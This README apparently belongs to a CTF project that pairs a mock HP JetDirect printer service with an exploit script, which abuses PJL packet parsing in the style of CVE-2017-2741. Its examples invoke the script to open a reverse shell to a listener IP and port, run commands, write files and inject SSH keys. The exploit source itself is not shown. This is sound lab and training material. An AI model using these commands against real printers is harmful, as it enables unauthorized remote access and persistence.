# Jet-Direct Pwn Challenge

## ⚠️Responsible Usage Notice
This project is intended for educational and authorized security testing purposes only.
Unauthorized use of this program against systems you do not own or have explicit permission
to test is strictly prohibited and may be illegal. Always obtain proper authorization before
running any form of penetration testing or exploitation activity. The creator assumes no
liability for misuse or damage caused by improper or unlawful use of this software.

## About
While participating in a CTF challenge I needed to attack a program simulating a HP Printer,
attacking printers is new to me despite that I enjoy a challenge. I enjoyed this challenge
as it took me on an adventure about learning PJL and how to craft these packets the printer
parses and executes; this is inspired by [CVE-2017-2741](https://www.rapid7.com/db/modules/exploit/linux/misc/hp_jetdirect_path_traversal/), but this is not a POC for that
vulnerability.

## Usage
Running the mock printer-service locally
```console
python3 jetprinter.py <PORT> <ROOT_DIR>
```

Running the exploit script that attacks [jetprinter.py](./jetprinter.py)
```console
usage: exploit.py [-h] [--rhost RHOST] [--rport RPORT] [-d DIR] [-T] [-v] {shell,keygen} ...

positional arguments:
  {shell,keygen}

options:
  -h, --help      show this help message and exit
  --rhost RHOST   HP Printer Remote Host
  --rport RPORT   HP Printer Remote Port
  -d, --dir DIR   Directory to write file in
  -T, --test      Test file-write
  -v, --verbose   Enable verbose output
```

## Examples
```bash
# default rev-shell based on CVE
python3 exploit.py shell -l {IP} -p {PORT}

# run defined command
python3 exploit.py shell -l {IP} -p {PORT} -c "id"

# control what directory the rev-shell script is written to
python3 exploit.py shell -l {IP} -p {PORT} --dir /tmp

# test file write
python3 exploit.py --dir /tmp -T

# inject ssh key
python3 exploit.py keygen -u {username}
```
